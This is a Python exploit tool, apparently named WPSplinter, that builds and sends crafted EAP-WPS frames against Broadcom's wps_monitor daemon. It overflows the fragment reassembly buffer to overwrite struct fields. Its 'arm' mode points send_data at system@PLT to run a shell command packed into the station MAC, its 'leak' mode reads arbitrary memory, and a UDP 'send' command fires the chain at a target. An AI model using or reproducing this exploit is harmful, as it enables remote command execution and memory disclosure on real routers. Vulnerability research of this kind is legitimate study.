#!/usr/bin/env python3
"""WPSplinter frame builder — Broadcom wps_monitor EAP-WPS reassembly overflow.

**Offline / pcap only.** This module builds frame chains for analysis, unit
tests and packet captures. It has no session state, so it cannot follow the
EAP id sequence a live daemon enforces — use ``wifit3_wpsplinter.py`` for that.
An earlier revision emitted single oversized frames and a hardcoded final
FACK id; both are fixed here, and the fragment arithmetic now comes from
``ap_eap_model`` so there is one implementation instead of two.

Mechanics verified against Broadcom ap_eap_sm.c 279189 (2011-08-23) in this
directory:

  ap_eap_sm_process_frag() copies
      eap_msg + 32 (+2 on the first fragment)  ->  frags_received[total_received]
  with length wps_len - LF, where wps_len = EAP length field - 14. The
  declared total lives in the attacker LF field and is only compared against
  itself (line 706), so the copy walks past frags_received[2048] into the
  struct tail.

  After the copy, MF set  ->  ap_eap_sm_sendFACK() -> ap_eap_sm_sendEapol()
  -> send_data(msg_to_send, 32). sendEapol fills msg_to_send[0..5] from
  sta_mac, so the station MAC is the first six bytes of r0 for the hijacked
  call. That is the ARM command carrier.

  Tail offsets, frags_received = 0 (32-bit layout, confirmed by repro.c):
      0x800 total_bytes_to_recv   0x804 total_received
      0x808 next_frag_to_send     0x80C frag_size
      0x81C last_sent             0x838 send_data
      0x83C eap_frag_threshold

  Payloads larger than EAP_WPS_FRAG_MAX (1398) must be split; the daemon
  drops a single oversized EAP frame.

Frames
  identity   EAP-Response/Identity "WFA-SimpleConfig-Enrollee-1-0"
  probe      expanded WPS_MSG, total 0, no payload   (hostapd ACKs, wps_monitor fails)
  cap        expanded WPS_MSG, MF|LF total 0xFFFF, empty payload  (patch check: FRAG_ACK)
  write      expanded WPS_MSG, MF|LF, payload lands writes on struct fields
  arm        write(0x838 = system@PLT) with the command in the station MAC
  leak       write(next_frag_to_send = target - advance, frag_size = advance + n), then fack
  fack       expanded WPS_FRAG_ACK (0x06), no payload

  EAP ids are derived, not hardcoded: the daemon increments its id before each
  FRAG_ACK, so fragment i is sent with id (start + i) and the final FACK with
  id (start + fragment_count).

usage
  wpsplinter.py build --kind cap    --out frag.bin --pcap chain.pcap
  wpsplinter.py build --kind arm    --cmd 'ls;#' --system-plt 0x9ab4 --out arm.bin
  wpsplinter.py build --kind write  --write 0x838=4832a000 --body b.bin
  wpsplinter.py build --kind leak   --next-frag 0x10000 --frag-size 1398 --out l.bin
  wpsplinter.py send  --pcap chain.pcap --udp 192.168.1.1:28007
"""
import argparse
import socket
import struct
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from ap_eap_model import (  # noqa: E402
    EAP_WPS_FRAG_MAX as FRAG_MAX,
    fragment_payload,
    overflow_payload as _overflow_payload,
)

ETHER_TYPE_8021X = 0x888E
EAPOL_HEADER_LEN = 18          # ether(14) + 802.1X(4)
WPS_HDR_LEN = 14               # sizeof(WpsEapHdr), the WSC header only

EAP_RESPONSE = 2
EAP_TYPE_IDENTITY = 1
EAP_TYPE_EXPANDED = 254
WFA_VENDOR_ID = b"\x00\x37\x2a"
WFA_VENDOR_TYPE = struct.pack(">I", 1)

WSC_MSG = 0x04
WSC_FRAG_ACK = 0x06
FLAG_MF = 0x01
FLAG_LF = 0x02

IDENTITY_ENROLLEE = b"WFA-SimpleConfig-Enrollee-1-0"

# Field offsets measured from frags_received[0]. All tail members are 4-byte
# aligned with no interior padding, so these are invariant across 32-bit
# compilers; reproduced by the 32-bit build of repro.c (send_data +0x838).
FIELD = {
    "total_bytes_to_recv": 0x800,
    "total_received": 0x804,
    "next_frag_to_send": 0x808,
    "frag_size": 0x80C,
    "ap_m2d_len": 0x810,
    "ap_m2d_data": 0x814,
    "flags": 0x818,
    "last_sent": 0x81C,
    "last_sent_len": 0x820,
    "resent_count": 0x824,
    "last_check_time": 0x828,
    "send_count": 0x82C,
    "mc_dev": 0x830,
    "parse_msg": 0x834,
    "send_data": 0x838,
    "eap_frag_threshold": 0x83C,
}


def parse_mac(s):
    b = bytes(int(x, 16) for x in s.split(":"))
    if len(b) != 6:
        raise ValueError(f"bad MAC {s}")
    return b


def mac_str(b):
    return ":".join("%02x" % x for x in b)


def frame(src, dst, body, ptype=0):
    return dst + src + struct.pack(">H", ETHER_TYPE_8021X) + struct.pack(">BBH", 2, ptype, len(body)) + body


def eap_body(code, eap_id, eap_type, data):
    return struct.pack(">BBH", code, eap_id, 4 + 1 + len(data)) + bytes([eap_type]) + data


def identity_frame(src, dst, eap_id):
    return frame(src, dst, eap_body(EAP_RESPONSE, eap_id, EAP_TYPE_IDENTITY, IDENTITY_ENROLLEE))


def wsc_header(eap_id, body_len, opcode, flags):
    hdr = (struct.pack(">BBH", EAP_RESPONSE, eap_id, WPS_HDR_LEN + body_len)
           + bytes([EAP_TYPE_EXPANDED]) + WFA_VENDOR_ID + WFA_VENDOR_TYPE
           + bytes([opcode, flags]))
    assert len(hdr) == WPS_HDR_LEN
    return hdr


def wsc_frame(src, dst, eap_id, payload, opcode=WSC_MSG, declared=None, mf=False):
    """One expanded WPS frame. `declared` set -> LF field prepended, LF flag set."""
    flags = (FLAG_MF if mf else 0) | (FLAG_LF if declared is not None else 0)
    body = (struct.pack(">H", declared) if declared is not None else b"") + payload
    if WPS_HDR_LEN + len(body) > 0xFFFF:
        raise ValueError("EAP length overflows 16 bits")
    return frame(src, dst, wsc_header(eap_id, len(body), opcode, flags) + body)


def probe_frame(src, dst, eap_id):
    """qkaiser fingerprint: total 0, no payload."""
    return wsc_frame(src, dst, eap_id, b"", declared=0)


def cap_frame(src, dst, eap_id):
    """Patch check: the copy path runs, but only inside frags_received.

    The length check at ap_eap_sm.c:706 evaluates
        total_bytes_to_recv < (uint32)(wps_data_received + wps_len)
    with wps_data_received = -14 and wps_len unsigned. Below 12 payload bytes
    the sum wraps to ~2^32 and the frame is rejected, so carry 12 bytes; they
    land at frags_received[14..25].
    """
    return wsc_frame(src, dst, eap_id, b"\x00" * 12, declared=0xFFFF, mf=True)


def fack_frame(src, dst, eap_id):
    return wsc_frame(src, dst, eap_id, b"", opcode=WSC_FRAG_ACK)


def overflow_payload(writes, filler=0x41):
    """Payload (post-LF) that lands each write at the field offset.

    Data byte 0 lands at frags_received[14], so field offset N sits at
    payload[N - 14]. Copy length equals payload length; the last write byte
    therefore lands exactly on its field.

    Delegates to ``ap_eap_model`` so the builder and the offline model cannot
    drift apart.
    """
    return _overflow_payload(writes, filler)


def overflow_frame(src, dst, eap_id, writes, filler=0x41, mf=True):
    return wsc_frame(src, dst, eap_id, overflow_payload(writes, filler), declared=0xFFFF, mf=mf)


def overflow_chain(src, dst, eap_id, writes, filler=0x41, final_mf=True):
    """Fragment an overflow payload and derive each frame's EAP id.

    The daemon increments its id before every FRAG_ACK, so fragment ``i`` is
    sent with id ``eap_id + i``. Only the first fragment carries LF; every
    fragment except possibly the last carries MF.
    """
    chunks = fragment_payload(overflow_payload(writes, filler))
    frames = []
    for i, chunk in enumerate(chunks):
        more = i < len(chunks) - 1 or final_mf
        frames.append(wsc_frame(src, dst, (eap_id + i) & 0xFF, chunk,
                                declared=0xFFFF if i == 0 else None, mf=more))
    return frames


ENDIAN = ">"


def u32(v):
    return struct.pack(ENDIAN + "I", v & 0xFFFFFFFF)


def command_mac(cmd):
    """Station MAC carrying a shell command for the hijacked send_data call.

    sendEapol copies sta_mac into msg_to_send[0..5] before send_data(msg_to_send)
    runs, so the command is the first six bytes of a C string that continues
    into the AP MAC. End it with ';#' (comment) or a NUL byte to terminate.
    First byte must be unicast (even) or the frame is dropped by the stack.
    """
    raw = cmd.encode("latin-1")
    if len(raw) > 6:
        raise ValueError(f"command must fit in 6 bytes, got {len(raw)}")
    mac = raw.ljust(6, b"\x00")
    if mac[0] & 1:
        raise ValueError(f"first byte 0x{mac[0]:02x} is multicast; pick a command starting with an even byte")
    if mac in (b"\x00" * 6, b"\xff" * 6):
        raise ValueError("invalid station MAC")
    return mac


def build(kind, src, dst, eap_id, args):
    """Return the frame chain for ``kind``.

    Every chain that overflows the reassembler is fragmented and its EAP ids
    are derived from ``eap_id``; nothing here assumes a fixed fragment count.
    The id is one byte on the wire, so every increment is masked — a session
    that starts at 255 wraps to 0, exactly as the daemon's own counter does.
    """
    eap_id &= 0xFF
    if kind == "identity":
        return [identity_frame(src, dst, eap_id)]
    if kind == "probe":
        return [identity_frame(src, dst, eap_id),
                probe_frame(src, dst, (eap_id + 1) & 0xFF)]
    if kind == "cap":
        return [identity_frame(src, dst, eap_id),
                cap_frame(src, dst, (eap_id + 1) & 0xFF)]
    if kind == "fack":
        return [fack_frame(src, dst, eap_id)]
    if kind == "write":
        chain = overflow_chain(src, dst, eap_id + 1, args.writes, final_mf=args.mf)
        return [identity_frame(src, dst, eap_id)] + chain
    if kind == "leak":
        # sendNextFrag advances the pointer by `advance` and then subtracts
        # `advance` from frag_size before deciding how much to send, so the
        # stored value has to be advance + the number of bytes to read. The
        # live carrier (wifit3_wpsplinter.fire) and probe_dump.Reader both use
        # that convention; the builder must not drift from it.
        # `--frag-size` defaults to advance - 1: the largest read that both
        # fits the `<= advance` bound and leaves a leftover below the
        # eap_frag_threshold, so the FRAGMENTING guard clears afterwards.
        frag_size = args.advance - 1 if args.frag_size is None else args.frag_size
        if not 1 <= frag_size <= args.advance:
            raise ValueError("frag_size must be between 1 and advance")
        writes = {FIELD["next_frag_to_send"]: u32(args.next_frag - args.advance),
                  FIELD["frag_size"]: u32(args.advance + frag_size)}
        chain = overflow_chain(src, dst, eap_id + 1, writes, final_mf=True)
        fack_id = (eap_id + 1 + len(chain)) & 0xFF
        return [identity_frame(src, dst, eap_id)] + chain + [fack_frame(src, dst, fack_id)]
    if kind == "arm":
        mac = command_mac(args.cmd)
        writes = {FIELD["send_data"]: u32(args.system_plt)}
        chain = overflow_chain(mac, dst, eap_id + 1, writes, final_mf=True)
        return [identity_frame(mac, dst, eap_id)] + chain
    raise ValueError(kind)


def write_pcap(path, frames):
    with open(path, "wb") as f:
        f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 262144, 1))
        for i, fr in enumerate(frames):
            f.write(struct.pack("<IIII", 1000 + i, 0, len(fr), len(fr)))
            f.write(fr)


def parse_writes(items):
    writes = {}
    for item in items:
        off, _, hexval = item.partition("=")
        off = int(off, 0)
        val = bytes.fromhex(hexval)
        writes[off] = val
        print(f"  write 0x{off:03x} <- {val.hex()}")
    return writes


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)

    b = sub.add_parser("build")
    b.add_argument("--kind", required=True,
                   choices=["identity", "probe", "cap", "fack", "write", "leak", "arm"])
    b.add_argument("--src", default="02:00:00:00:00:01")
    b.add_argument("--dst", default="02:00:00:00:00:02")
    b.add_argument("--eap-id", type=int, default=1)
    b.add_argument("--endian", choices=["big", "little"], default="big",
                   help="target pointer endianness; Ubee/BCM3384 userland is big-endian MIPS")
    b.add_argument("--write", action="append", default=[], metavar="OFF=HEX",
                   help="field write for --kind write; raw hex bytes")
    b.add_argument("--mf", action="store_true", default=True,
                   help="keep MF set on the last write fragment (default; --no-mf to clear)")
    b.add_argument("--no-mf", dest="mf", action="store_false",
                   help="clear MF on the last fragment so the message is dispatched")
    b.add_argument("--cmd", default="ls;#", help="station MAC command for --kind arm")
    b.add_argument("--system-plt", type=lambda s: int(s, 0), help="system@PLT for --kind arm")
    b.add_argument("--next-frag", type=lambda s: int(s, 0),
                   help="leak: absolute address to read; writes (address - advance)")
    b.add_argument("--advance", type=lambda s: int(s, 0), default=FRAG_MAX,
                   help="eap_frag_threshold the daemon adds to the pointer before reading")
    b.add_argument("--frag-size", type=lambda s: int(s, 0), default=None,
                   help="leak: number of bytes to read (stored as advance + this); "
                        "defaults to advance - 1, the largest value that clears the "
                        "fragmenting guard")
    b.add_argument("--out", help="raw frames concatenated")
    b.add_argument("--body", help="EAP body of the last frame (feed repro.exe)")
    b.add_argument("--pcap", help="pcap of the chain")

    s = sub.add_parser("send")
    s.add_argument("--pcap", required=True)
    s.add_argument("--udp", required=True, help="host:port of wps_monitor EAP socket")

    args = ap.parse_args()
    if args.cmd == "send":
        with open(args.pcap, "rb") as f:
            data = f.read()
        pos = 24
        frames = []
        while pos + 16 <= len(data):
            _, _, incl, _ = struct.unpack("<IIII", data[pos:pos + 16])
            pos += 16
            frames.append(data[pos:pos + incl])
            pos += incl
        host, port = args.udp.rsplit(":", 1)
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        for fr in frames:
            sock.sendto(fr, (host, int(port)))
            print(f"sent {len(fr)} bytes")
        sock.close()
        return

    global ENDIAN
    ENDIAN = ">" if args.endian == "big" else "<"
    args.writes = parse_writes(args.write)
    if args.kind == "arm" and args.system_plt is None:
        raise SystemExit("--kind arm needs --system-plt")
    if args.kind == "leak" and args.next_frag is None:
        raise SystemExit("--kind leak needs --next-frag")
    if args.kind == "write" and not args.writes:
        raise SystemExit("--kind write needs --write")

    src = command_mac(args.cmd) if args.kind == "arm" else parse_mac(args.src)
    dst = parse_mac(args.dst)
    frames = build(args.kind, src, dst, args.eap_id, args)

    print(f"src {mac_str(src)}  dst {mac_str(dst)}  kind {args.kind}")
    for i, fr in enumerate(frames):
        eap_id = fr[19]
        opcode = fr[30] if len(fr) > 31 else 0
        flags = fr[31] if len(fr) > 31 else 0
        tag = []
        if opcode == WSC_FRAG_ACK:
            tag.append("FACK")
        if flags & FLAG_LF:
            tag.append("LF")
        if flags & FLAG_MF:
            tag.append("MF")
        print(f"frame {i}: {len(fr):5d} bytes  eap_id={eap_id:3d}  {'|'.join(tag) or '-'}")

    if args.out:
        with open(args.out, "wb") as f:
            for fr in frames:
                f.write(fr)
        print(f"wrote {args.out}")
    if args.body:
        body = frames[-1][EAPOL_HEADER_LEN:]
        with open(args.body, "wb") as f:
            f.write(body)
        print(f"wrote {args.body} ({len(body)} bytes, EAP body)")
    if args.pcap:
        write_pcap(args.pcap, frames)
        print(f"wrote {args.pcap}")


if __name__ == "__main__":
    main()
